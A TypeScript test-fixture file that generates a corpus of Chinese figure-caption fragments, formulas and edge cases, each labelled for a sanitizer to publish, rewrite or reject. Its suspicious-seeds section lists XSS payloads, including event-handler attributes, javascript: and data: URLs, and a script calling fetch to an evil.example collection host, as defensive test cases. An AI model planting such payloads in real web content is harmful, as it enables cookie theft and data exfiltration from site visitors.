import type {
  BoundaryKind,
  CaptionFragment,
  Carrier,
  IssueCategory,
  Scale,
  Verdict,
} from '../src/core/types.js';

export interface Seed {
  key: string;
  carrier: Carrier;
  kind: BoundaryKind;
  partner: string;
  figureNo: string;
  text: string;
  verdict: Verdict;
  categories: IssueCategory[];
  fidelity: boolean;
  duplicateGroup?: string;
}

export interface CorpusBuild {
  profile: Scale;
  fragments: CaptionFragment[];
  seedByFragmentId: Map<string, Seed>;
}

const PARTNERS = ['南岭地质研究院', '海河测绘中心', '绿洲生态所', '古城考古队', '云岭气象站'];

function seed(
  list: Seed[],
  input: Omit<Seed, 'partner' | 'figureNo' | 'fidelity'> & {
    partner?: string;
    figureNo?: string;
    fidelity?: boolean;
  },
  index: number,
  overrides: { partner?: string; figureNo?: string } = {},
): void {
  const { fidelity = false, ...seedInput } = input;
  list.push({
    ...seedInput,
    fidelity,
    partner: overrides.partner ?? input.partner ?? PARTNERS[index % PARTNERS.length],
    figureNo: overrides.figureNo ?? input.figureNo ?? `FIG-${String(index + 1).padStart(3, '0')}`,
  });
}

function nestedFraction(depth: number): string {
  if (depth <= 0) return 'x_{0}^{2}+\\sum_{i=1}^{n}i';
  return `\\frac{${nestedFraction(depth - 1)}}{\\sqrt{${depth}+x_{${depth}}}}`;
}

function longFormulaText(seedIndex: number): string {
  const head = nestedFraction(16 + (seedIndex % 4));
  const tail = Array.from({ length: 96 }, (_, index) => {
    const value = (index + seedIndex) % 17;
    return `a_{${value}}^{${value + 1}}\\frac{${value}}{${value + 1}}`;
  }).join('+');
  return `$${head}+${tail}$`;
}

const FORMULA_PATTERNS: Array<(n: number) => string> = [
  (n) => `$\\frac{${n + 1}}{${n + 2}}$`,
  (n) => `$\\frac{\\frac{a_${n}}{b_${n}}}{\\frac{c_${n}}{d_${n}}}$`,
  (n) => `$x^{${n + 2}}+y^{${n + 3}}=r^{2}$`,
  (n) => `$v_{i+${n % 5}}=\\frac{\\Delta x_i}{\\Delta t}$`,
  (n) => `$$\\frac{\\partial f_{${n}}}{\\partial x}+\\frac{\\partial f_{${n}}}{\\partial y}=0$$`,
  (n) => `\\(E_{${n}}=m c^{2}\\)`,
  (n) => `\\[\\sum_{i=1}^{${n + 10}} i = \\frac{${n + 10}(${n + 11})}{2}\\]`,
  (n) => `$\\sqrt{\\frac{a^{${n + 1}}+b^{2}}{2}}$`,
  (n) => `$T_{\\max}=\\max_{1\\le i\\le ${n + 3}}T_i$`,
  (n) => `$\\alpha_${n}+\\beta_${n}=\\gamma_${n}$`,
  (n) => `$\\frac{\\sqrt{x+${n}}}{x^{2}-1}$`,
  (_n) => `$P(A\\mid B)=\\frac{P(A\\cap B)}{P(B)}$`,
  (n) => `$\\int_{0}^{${n + 1}} f(x)\\,dx$`,
  (n) => `$\\binom{${n + 4}}{2}=\\frac{(${n + 4})(${n + 3})}{2}$`,
  (n) => `$\\log_{${n + 2}}(x+1)$`,
  (n) => `$a_{${n}ij}^{k}=\\frac{i+j}{k}$`,
  (n) => `$\\Delta H_{${n}} = H_{out}-H_{in}$`,
  (n) => `$\\rho_{${n}} = \\frac{m_{${n}}}{V_{${n}}}$`,
  (n) => `$\\lambda_{${n}} = \\frac{v}{f_{${n}}}$`,
  (n) => `图版 ${n + 1} 的高程差为 $\\Delta h_{${n}}=h_2-h_1$；该公式后的“图版编号 ${n + 1}”必须留在公式节点外。`,
  (n) => `正文起点 $a_${n}=1$ 中间可见文字 $b_${n}=2$ 公式之后的结尾正文。`,
  (n) => `$$\\frac{1}{\\sqrt{2\\pi\\sigma_{${n}}^{2}}}\\exp\\left(-\\frac{(x-\\mu)^{2}}{2\\sigma^{2}}\\right)$$\n\n图版 ${n + 1} 的正态曲线说明在显示公式闭合后另起段落，不得被并入公式根。`,
  (n) => `成本为 ${n * 10 + 5}\\$ 每米；控制公式 $c_{${n}}=5m_{${n}}$ 结束后是本行正文。`,
  (n) => `$\\left(\\frac{U_{${n}}}{R}\\right)^{2}=I_{${n}}^{2}$`,
];

const LEGAL_CONTENT_PATTERNS: Array<(n: number) => { carrier: Carrier; kind: BoundaryKind; text: string }> = [
  (n) => ({
    carrier: 'figure',
    kind: 'figure-marker',
    text: `图版 ${String(n + 1).padStart(3, '0')}：研究区地形与观测断面。[[svg:chart:FIG-${n + 1}|高程曲线示意]] 站内图版链接：[查看图版 ${n + 1}](/figures/FIG-${String(n + 1).padStart(3, '0')})。`,
  }),
  (n) => ({
    carrier: 'legend',
    kind: 'figure-marker',
    text: `图例 ${n + 1}：[[svg:map:LEG-${n + 1}-A|测站与断裂位置]] 圆点为测站，折线为推测边界；[图例索引 ${n + 1}](/figures/legend-${n + 1})。`,
  }),
  (n) => ({
    carrier: 'body',
    kind: 'repeated-paragraph',
    text: `第一段：图版 ${n + 1} 展示采样点、剖面线与地形底图的对应关系。\n\n第二段：[正文备注 ${n + 1}](/body/notes/${n + 1}) 记录了合作机构的核对意见，段落边界保持独立。`,
  }),
  (n) => ({
    carrier: 'inline',
    kind: 'inline-supplement',
    text: `行内补充 ${n + 1}：误差 $\\sigma_{${n + 1}}=0.${(n % 9) + 1}$，方法见 [补充说明 ${n + 1}](/inline/note-${n + 1})。`,
  }),
  (n) => ({
    carrier: 'figure',
    kind: 'figure-marker',
    text: `图版 ${n + 1} 的本地矢量图：[${n + 1} 号剖面 SVG](/images/figure-section-${(n % 8) + 1}.svg)，配合 [[svg:section:SEC-${n + 1}|剖面层级示意]] 使用。`,
  }),
  (_n) => ({
    carrier: 'body',
    kind: 'single-text',
    text: `样式声明仅作归档，不注入公开页面：font-family: "Noto Sans CJK SC", sans-serif; color: #1f2937; font-size: 14px; line-height: 1.7;`,
  }),
  (n) => ({
    carrier: 'body',
    kind: 'single-text',
    text: `图版说明 ${n + 1} 使用 **宋体风格标题** 与 \`等宽编号 FIG-${n + 1}\`，保证放大后仍可辨认。`,
  }),
  (n) => ({
    carrier: 'figure',
    kind: 'figure-marker',
    text: `相对站内链接也应归一：[图版 ${n + 1}](figures/FIG-${String(n + 1).padStart(3, '0')})；[[svg:marker:MK-${n + 1}|图版标记]] 位于说明文字之前。`,
  }),
  (n) => ({
    carrier: 'legend',
    kind: 'single-text',
    text: `图例 ${n + 1}：实线表示已验证边界，虚线表示推测边界，填充区域表示异常带；所有颜色由工程样式表统一控制。`,
  }),
  (n) => ({
    carrier: 'inline',
    kind: 'inline-supplement',
    text: `补充编号 [Q-${String(n + 1).padStart(4, '0')}](/questions/Q-${String(n + 1).padStart(4, '0')}) 对应公式 $y_{${n}}=kx_{${n}}+b$ 的观测记录。`,
  }),
  (n) => ({
    carrier: 'body',
    kind: 'repeated-paragraph',
    text: `图版 ${n + 1} 的比例尺为 1:${(n + 1) * 1000}。\n\n图版 ${n + 1} 的比例尺为 1:${(n + 1) * 1000}；重复段落作为独立片段内部段落保留。`,
  }),
  (n) => ({
    carrier: 'figure',
    kind: 'figure-marker',
    text: `[[svg:chart:CH-${n + 1}|统计柱状示意]] 数据口径见 [图版台账 ${n + 1}](/figures/ledger/${n + 1})，站内请求均由本地静态服务提供。`,
  }),
  (n) => ({
    carrier: 'body',
    kind: 'single-text',
    text: `本图版由合作机构回填，编号 FIG-${String(n + 1).padStart(3, '0')}；编辑核对后仅渲染受控文本、数学结构与本地图形标记。`,
  }),
  (n) => ({
    carrier: 'inline',
    kind: 'inline-supplement',
    text: `行内记号 $\\eta_{${n}}=\\frac{\\sum w_i x_i}{\\sum w_i}$ 与 [权重说明](/inline/weights/${n + 1}) 位于同一条补充说明中。`,
  }),
  (n) => ({
    carrier: 'legend',
    kind: 'figure-marker',
    text: `[[svg:map:MAP-${n + 1}|区域示意]] 图例项：圆形=测点，方形=桩号，三角=控制点；链接 [图例表 ${n + 1}](/figures/legend-table/${n + 1})。`,
  }),
  (_n) => ({
    carrier: 'body',
    kind: 'single-text',
    text: `排版约束：桌面与平板视口下图版说明均保持可读行距；数学符号使用 MathML 语义节点，不把整段说明降级为纯文本。`,
  }),
];

function buildEdgeSeeds(list: Seed[]): void {
  const base = list.length;
  seed(list, {
    key: 'EDGE-EMPTY-01', carrier: 'body', kind: 'empty', verdict: 'public', categories: [], fidelity: false,
    text: '',
  }, base);
  seed(list, {
    key: 'EDGE-WHITESPACE-02', carrier: 'body', kind: 'empty', verdict: 'public', categories: [], fidelity: false,
    text: '   \n\t \n  ',
  }, base + 1);
  seed(list, {
    key: 'EDGE-SINGLE-TEXT-03', carrier: 'body', kind: 'single-text', verdict: 'public', categories: [], fidelity: false,
    text: '图版 001：研究区位置、观测断面与采样点分布。',
  }, base + 2);
  seed(list, {
    key: 'EDGE-SINGLE-TEXT-04', carrier: 'inline', kind: 'single-text', verdict: 'public', categories: [], fidelity: false,
    text: '补充说明：采样时间为 2026-12-11，坐标采用 CGCS2000 坐标系。',
  }, base + 3);
  seed(list, {
    key: 'EDGE-DUP-PARAGRAPH-05', carrier: 'body', kind: 'repeated-paragraph', verdict: 'public', categories: [], fidelity: false,
    duplicateGroup: 'DUP-PARAGRAPH-12',
    text: '图版 12 展示断层破碎带与钻孔位置的对应关系。\n\n图版 12 展示断层破碎带与钻孔位置的对应关系。',
  }, base + 4, { figureNo: 'FIG-012' });
  seed(list, {
    key: 'EDGE-DUP-LEGEND-06', carrier: 'legend', kind: 'repeated-paragraph', verdict: 'public', categories: [], fidelity: false,
    duplicateGroup: 'DUP-LEGEND-07',
    text: '图例：实线为断层，虚线为推测边界，圆点为钻孔。\n\n图例：实线为断层，虚线为推测边界，圆点为钻孔。',
  }, base + 5, { figureNo: 'LEG-007' });
  seed(list, {
    key: 'EDGE-LONG-FORMULA-07', carrier: 'formula', kind: 'long-formula', verdict: 'public', categories: [], fidelity: true,
    text: longFormulaText(0),
  }, base + 6, { figureNo: 'FORMULA-LONG-01' });
  seed(list, {
    key: 'EDGE-LONG-MIXED-08', carrier: 'formula', kind: 'long-formula', verdict: 'public', categories: [], fidelity: true,
    text: `超长公式见图版 8：${longFormulaText(2)} 公式闭合后的图版正文必须留在数学节点之外，且与下一条片段保持独立边界。`,
  }, base + 7, { figureNo: 'FORMULA-LONG-02' });
}

function buildFormulaSeeds(list: Seed[]): void {
  const base = list.length;
  let serial = 0;
  for (let cycle = 0; cycle < 4; cycle += 1) {
    FORMULA_PATTERNS.forEach((pattern, patternIndex) => {
      const n = cycle * 21 + patternIndex + 1;
      const text = pattern(n);
      const carrier: Carrier = patternIndex % 5 === 0 ? 'body' : patternIndex % 3 === 0 ? 'inline' : 'formula';
      seed(list, {
        key: `FORMULA-${String(serial + 1).padStart(3, '0')}`,
        carrier,
        kind: text.includes('\n\n') ? 'mixed-prose-formula' : 'formula-only',
        verdict: 'public',
        categories: [],
        fidelity: true,
        text,
      }, base + serial, { figureNo: `MATH-${String(serial + 1).padStart(3, '0')}` });
      serial += 1;
    });
  }
}

function buildLegalContentSeeds(list: Seed[]): void {
  const base = list.length;
  let serial = 0;
  for (let cycle = 0; cycle < 3; cycle += 1) {
    LEGAL_CONTENT_PATTERNS.forEach((pattern, patternIndex) => {
      const built = pattern(cycle * 16 + patternIndex + 1);
      seed(list, {
        key: `CONTENT-${String(serial + 1).padStart(3, '0')}`,
        carrier: built.carrier,
        kind: built.kind,
        verdict: 'public',
        categories: [],
        fidelity: built.text.includes('$'),
        text: built.text,
      }, base + serial, { figureNo: `CAP-${String(serial + 1).padStart(3, '0')}` });
      serial += 1;
    });
  }
}

function buildSuspiciousSeeds(list: Seed[]): void {
  const base = list.length;
  let serial = 0;
  const add = (
    input: Omit<Seed, 'partner' | 'figureNo' | 'fidelity'> & { figureNo?: string; fidelity?: boolean },
  ): void => {
    seed(list, input, base + serial, { figureNo: input.figureNo ?? `RISK-${String(serial + 1).padStart(3, '0')}` });
    serial += 1;
  };
  const mathCategory: IssueCategory = 'math-nested-markup';
  const foreignCategory: IssueCategory = 'foreign-namespace-element';
  const eventCategory: IssueCategory = 'event-attribute';
  const linkCategory: IssueCategory = 'link-writing';

  add({ key: 'RISK-MATH-01', carrier: 'formula', kind: 'suspicious', verdict: 'rewrite', categories: [mathCategory], text: '$\\frac{<b>1</b>}{2}$' });
  add({ key: 'RISK-MATH-02', carrier: 'formula', kind: 'suspicious', verdict: 'rewrite', categories: [mathCategory], text: '$x_{<span class="term">i</span>}$' });
  add({ key: 'RISK-MATH-03', carrier: 'formula', kind: 'suspicious', verdict: 'rewrite', categories: [mathCategory], text: '$\\frac{<em>a</em>}{<strong>b</strong>}$' });
  add({ key: 'RISK-MATH-04', carrier: 'formula', kind: 'suspicious', verdict: 'rewrite', categories: [mathCategory], text: '$y_{<i data-index="3">k</i>}$' });
  add({ key: 'RISK-MATH-05', carrier: 'formula', kind: 'suspicious', verdict: 'reject', categories: [mathCategory, eventCategory], text: '$x_{<b onclick="alert(1)">i</b>}$' });
  add({ key: 'RISK-MATH-06', carrier: 'formula', kind: 'suspicious', verdict: 'reject', categories: [mathCategory, eventCategory], text: '$\\frac{<script>alert(1)</script>}{2}$' });
  add({ key: 'RISK-MATH-07', carrier: 'formula', kind: 'suspicious', verdict: 'rewrite', categories: [mathCategory], text: '$\\sqrt{<svg xmlns="http://www.w3.org/2000/svg"><circle r="2"/></svg>}$' });
  add({ key: 'RISK-MATH-08', carrier: 'formula', kind: 'suspicious', verdict: 'reject', categories: [mathCategory, linkCategory], text: '$a^{<a href="javascript:alert(1)">x</a>}$' });
  add({ key: 'RISK-MATH-09', carrier: 'formula', kind: 'suspicious', verdict: 'reject', categories: [mathCategory, linkCategory], text: '$\\frac{<img src="https://evil.example/a.png">}{1}$' });
  add({ key: 'RISK-MATH-10', carrier: 'formula', kind: 'suspicious', verdict: 'reject', categories: [mathCategory, eventCategory], text: '$z_{<span onmouseover="steal()">n</span>}$' });
  add({ key: 'RISK-MATH-11', carrier: 'formula', kind: 'suspicious', verdict: 'rewrite', categories: [mathCategory], text: '$<strong><em>x</em></strong>+1$' });
  add({ key: 'RISK-MATH-12', carrier: 'formula', kind: 'suspicious', verdict: 'rewrite', categories: [mathCategory], text: '$$\\frac{<span>1</span>}{2}$$ 嵌套标记之后的正文仍应在公式退出边界外。' });
  add({ key: 'RISK-MATH-13', carrier: 'formula', kind: 'suspicious', verdict: 'reject', categories: [mathCategory, eventCategory], text: '$x_{<b style="expression(alert(1))">k</b>}$' });
  add({ key: 'RISK-MATH-14', carrier: 'formula', kind: 'suspicious', verdict: 'rewrite', categories: [mathCategory], text: '$x_{<b>i}$' });

  add({ key: 'RISK-FOREIGN-01', carrier: 'figure', kind: 'suspicious', verdict: 'rewrite', categories: [foreignCategory], text: '<svg xmlns="http://www.w3.org/2000/svg" width="96" height="56" viewBox="0 0 96 56"><rect x="1" y="1" width="94" height="54" rx="6"/><path d="M8 44 L24 34 L38 39 L54 20 L70 27 L88 10"/></svg>' });
  add({ key: 'RISK-FOREIGN-02', carrier: 'figure', kind: 'suspicious', verdict: 'reject', categories: [foreignCategory, linkCategory], text: '<svg xmlns="http://www.w3.org/2000/svg"><image href="https://img.partner.example/figure.png" x="0" y="0" width="96" height="56"/></svg>' });
  add({ key: 'RISK-FOREIGN-03', carrier: 'figure', kind: 'suspicious', verdict: 'reject', categories: [foreignCategory, eventCategory], text: '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><circle cx="48" cy="28" r="20"/></svg>' });
  add({ key: 'RISK-FOREIGN-04', carrier: 'figure', kind: 'suspicious', verdict: 'reject', categories: [foreignCategory, eventCategory], text: '<svg:svg xmlns:svg="http://www.w3.org/2000/svg" svg:onload="alert(1)"><svg:path d="M0 0 L10 10"/></svg:svg>' });
  add({ key: 'RISK-FOREIGN-05', carrier: 'figure', kind: 'suspicious', verdict: 'reject', categories: [foreignCategory, linkCategory], text: '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><use xlink:href="https://cdn.partner.example/marker.svg#x"/></svg>' });
  add({ key: 'RISK-FOREIGN-06', carrier: 'formula', kind: 'suspicious', verdict: 'rewrite', categories: [foreignCategory], text: '<math xmlns="http://www.w3.org/1998/Math/MathML"><mfrac><mn>1</mn><mn>2</mn></mfrac></math>' });
  add({ key: 'RISK-FOREIGN-07', carrier: 'formula', kind: 'suspicious', verdict: 'reject', categories: [foreignCategory, eventCategory], text: '<math xmlns="http://www.w3.org/1998/Math/MathML" onload="alert(1)"><msup><mi>x</mi><mn>2</mn></msup></math>' });
  add({ key: 'RISK-FOREIGN-08', carrier: 'figure', kind: 'suspicious', verdict: 'rewrite', categories: [foreignCategory], text: '<foreignObject xmlns="http://www.w3.org/1999/xhtml"><div xmlns="http://www.w3.org/1999/xhtml">图版说明</div></foreignObject>' });
  add({ key: 'RISK-FOREIGN-09', carrier: 'figure', kind: 'suspicious', verdict: 'reject', categories: [foreignCategory, linkCategory], text: '<iframe src="https://partner.example/embed/figure" width="640" height="360"></iframe>' });
  add({ key: 'RISK-FOREIGN-10', carrier: 'figure', kind: 'suspicious', verdict: 'reject', categories: [foreignCategory, linkCategory], text: '<object data="https://partner.example/figure.swf" type="application/x-shockwave-flash"></object>' });
  add({ key: 'RISK-FOREIGN-11', carrier: 'figure', kind: 'suspicious', verdict: 'reject', categories: [foreignCategory, linkCategory], text: '<img src="https://img.partner.example/field.jpg" alt="野外图版">' });
  add({ key: 'RISK-FOREIGN-12', carrier: 'figure', kind: 'suspicious', verdict: 'reject', categories: [foreignCategory, eventCategory, linkCategory], text: '<svg xmlns="http://www.w3.org/2000/svg"><script>fetch("https://evil.example/collect")</script></svg>' });
  add({ key: 'RISK-FOREIGN-13', carrier: 'figure', kind: 'suspicious', verdict: 'rewrite', categories: [foreignCategory], text: '<xx:svg xmlns:xx="http://www.w3.org/2000/svg"><xx:rect width="10" height="10"/><xx:path d="M0 0 L10 10"/></xx:svg>' });
  add({ key: 'RISK-FOREIGN-14', carrier: 'figure', kind: 'suspicious', verdict: 'reject', categories: [foreignCategory, linkCategory], text: '<svg xmlns="http://www.w3.org/2000/svg" style="background:url(https://cdn.example/a.css)"><rect width="10" height="10"/></svg>' });

  add({ key: 'RISK-EVENT-01', carrier: 'body', kind: 'suspicious', verdict: 'reject', categories: [eventCategory], text: '<p onclick="alert(\'x\')">图版说明被点击</p>' });
  add({ key: 'RISK-EVENT-02', carrier: 'body', kind: 'suspicious', verdict: 'reject', categories: [eventCategory], text: '<a href="/figures/F-E02" onclick="steal(document.cookie)">站内图版</a>' });
  add({ key: 'RISK-EVENT-03', carrier: 'body', kind: 'suspicious', verdict: 'reject', categories: [eventCategory, foreignCategory], text: '<div onmouseover="track()">悬停图版</div>' });
  add({ key: 'RISK-EVENT-04', carrier: 'figure', kind: 'suspicious', verdict: 'reject', categories: [eventCategory, foreignCategory], text: '<img src="/images/local-figure.png" onerror="alert(1)" alt="本地图版">' });
  add({ key: 'RISK-EVENT-05', carrier: 'body', kind: 'suspicious', verdict: 'reject', categories: [eventCategory, foreignCategory], text: '<body onload="initPartner()">合作机构回填正文</body>' });
  add({ key: 'RISK-EVENT-06', carrier: 'inline', kind: 'suspicious', verdict: 'reject', categories: [eventCategory], text: '<span onpointerdown="evil()">行内注记</span>' });
  add({ key: 'RISK-EVENT-07', carrier: 'figure', kind: 'suspicious', verdict: 'reject', categories: [eventCategory, foreignCategory], text: '<img src="/images/local.png" onerror=alert(1)>' });
  add({ key: 'RISK-EVENT-08', carrier: 'inline', kind: 'suspicious', verdict: 'reject', categories: [eventCategory, foreignCategory], text: '<button onclick="a()" onmouseover="b()">外来控件</button>' });
  add({ key: 'RISK-EVENT-09', carrier: 'body', kind: 'suspicious', verdict: 'reject', categories: [eventCategory], text: '<p style="width: expression(alert(1))">旧版图注</p>' });
  add({ key: 'RISK-EVENT-10', carrier: 'inline', kind: 'suspicious', verdict: 'reject', categories: [eventCategory, foreignCategory], text: '<input type="text" onfocus="steal()">行内输入伪装' });

  add({ key: 'RISK-LINK-01', carrier: 'body', kind: 'suspicious', verdict: 'reject', categories: [linkCategory], text: '[合作机构图版](https://partner.example/figures/01.png)' });
  add({ key: 'RISK-LINK-02', carrier: 'figure', kind: 'suspicious', verdict: 'reject', categories: [linkCategory], text: '[CDN 图版](//cdn.partner.example/fig.svg)' });
  add({ key: 'RISK-LINK-03', carrier: 'inline', kind: 'suspicious', verdict: 'reject', categories: [linkCategory], text: '[详情](javascript:alert(document.cookie))' });
  add({ key: 'RISK-LINK-04', carrier: 'body', kind: 'suspicious', verdict: 'reject', categories: [linkCategory], text: '[图版文档](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)' });
  add({ key: 'RISK-LINK-05', carrier: 'body', kind: 'suspicious', verdict: 'reject', categories: [linkCategory], text: '<a href="https://partner.example/report">合作机构报告</a>' });
  add({ key: 'RISK-LINK-06', carrier: 'inline', kind: 'suspicious', verdict: 'reject', categories: [linkCategory], text: '<a href="javascript:fetch(\'https://evil.example\')">查看</a>' });
  add({ key: 'RISK-LINK-07', carrier: 'body', kind: 'suspicious', verdict: 'reject', categories: [linkCategory], text: '<a href="data:text/html,<script>alert(1)</script>">数据链接</a>' });
  add({ key: 'RISK-LINK-08', carrier: 'figure', kind: 'suspicious', verdict: 'rewrite', categories: [linkCategory], text: '[图版编号](figure:FIG-008)' });
  add({ key: 'RISK-LINK-09', carrier: 'body', kind: 'suspicious', verdict: 'rewrite', categories: [linkCategory], text: '合作机构原始地址：https://partner.example/archive/figure-09 ，请编辑确认是否迁移到站内。' });
  add({ key: 'RISK-LINK-10', carrier: 'body', kind: 'suspicious', verdict: 'reject', categories: [linkCategory, foreignCategory], text: '<link rel="stylesheet" href="https://fonts.partner.example/style.css">' });
}

export function buildBaseSeeds(): Seed[] {
  const seeds: Seed[] = [];
  buildEdgeSeeds(seeds);
  buildFormulaSeeds(seeds);
  buildLegalContentSeeds(seeds);
  buildSuspiciousSeeds(seeds);
  if (seeds.length !== 200) {
    throw new Error(`基准语料必须为 200 条，实际 ${seeds.length}`);
  }
  const keys = new Set(seeds.map((seedItem) => seedItem.key));
  if (keys.size !== seeds.length) throw new Error('基准语料种子编号重复');
  return seeds;
}

function fragmentFromSeed(seedItem: Seed, profile: Scale, ordinal: number, id: string): CaptionFragment {
  return {
    id,
    batch: profile,
    ordinal,
    carrier: seedItem.carrier,
    partner: seedItem.partner,
    figureNo: seedItem.figureNo,
    kind: seedItem.kind,
    text: seedItem.text,
  };
}

export function buildCorpus(profile: Scale): CorpusBuild {
  const seeds = buildBaseSeeds();
  const fragments: CaptionFragment[] = [];
  const seedByFragmentId = new Map<string, Seed>();

  if (profile === 'base') {
    seeds.forEach((seedItem, index) => {
      const id = `FC-B-${String(index + 1).padStart(4, '0')}`;
      fragments.push(fragmentFromSeed(seedItem, profile, index + 1, id));
      seedByFragmentId.set(id, seedItem);
    });
    return { profile, fragments, seedByFragmentId };
  }

  let ordinal = 0;
  for (const seedItem of seeds) {
    for (let instance = 0; instance < 3; instance += 1) {
      ordinal += 1;
      const id = `FC-T-${String(ordinal).padStart(4, '0')}`;
      const variantSeed: Seed = {
        ...seedItem,
        key: `${seedItem.key}#${instance + 1}`,
        partner: `${seedItem.partner}-批次${instance + 1}`,
        figureNo: `${seedItem.figureNo}-T${instance + 1}`,
      };
      fragments.push(fragmentFromSeed(variantSeed, profile, ordinal, id));
      seedByFragmentId.set(id, seedItem);
    }
  }
  if (fragments.length !== 600) throw new Error(`三倍语料必须为 600 条，实际 ${fragments.length}`);
  return { profile, fragments, seedByFragmentId };
}
